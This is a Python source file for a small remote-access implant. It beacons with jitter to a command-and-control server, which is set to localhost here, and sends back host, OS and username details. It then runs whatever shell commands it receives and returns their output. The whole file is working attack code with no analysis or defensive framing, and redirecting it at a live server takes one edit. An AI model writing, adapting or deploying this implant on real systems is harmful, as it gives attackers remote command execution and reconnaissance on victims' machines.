import socket
import json
import time
import random
import platform
import subprocess
import os

class SimpleImplant:
    def __init__(self):
        self.c2_host = 'localhost'
        self.c2_port = 8443
        self.agent_id = self.generate_id()
        self.beacon_interval = 10
        
    def generate_id(self):
        hostname = platform.node()
        username = os.getenv('USERNAME', 'unknown')
        return f"{hostname}-{username}-{random.randint(1000,9999)}"
    
    def collect_info(self):
        return {
            'agent_id': self.agent_id,
            'hostname': platform.node(),
            'os': platform.system(),
            'username': os.getenv('USERNAME', 'unknown')
        }
    
    def execute_command(self, command_data):
        try:
            cmd = command_data.get('cmd', '')
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=10)
            return {
                'success': True,
                'output': result.stdout.strip(),
                'error': result.stderr.strip()
            }
        except Exception as e:
            return {'success': False, 'error': str(e)}
    
    def beacon(self):
        while True:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(10)
                sock.connect((self.c2_host, self.c2_port))
                
                # Send system info
                system_info = self.collect_info()
                sock.send(json.dumps(system_info).encode())
                print(f"[+] Connected! ID: {self.agent_id}")
                
                # Receive command
                data = sock.recv(1024)
                if data:
                    command = json.loads(data.decode())
                    print(f"[+] Received: {command}")
                    
                    # Execute and send result
                    result = self.execute_command(command)
                    print(f"[+] Result: {result}")
                    sock.send(json.dumps(result).encode())
                
                sock.close()
                print("[-] Connection closed")
                
            except Exception as e:
                print(f"[-] Error: {e}")
            
            sleep_time = self.beacon_interval * (1 + random.uniform(-0.2, 0.2))
            print(f"[+] Sleeping {sleep_time:.1f}s...")
            time.sleep(sleep_time)

if __name__ == "__main__":
    implant = SimpleImplant()
    implant.beacon()
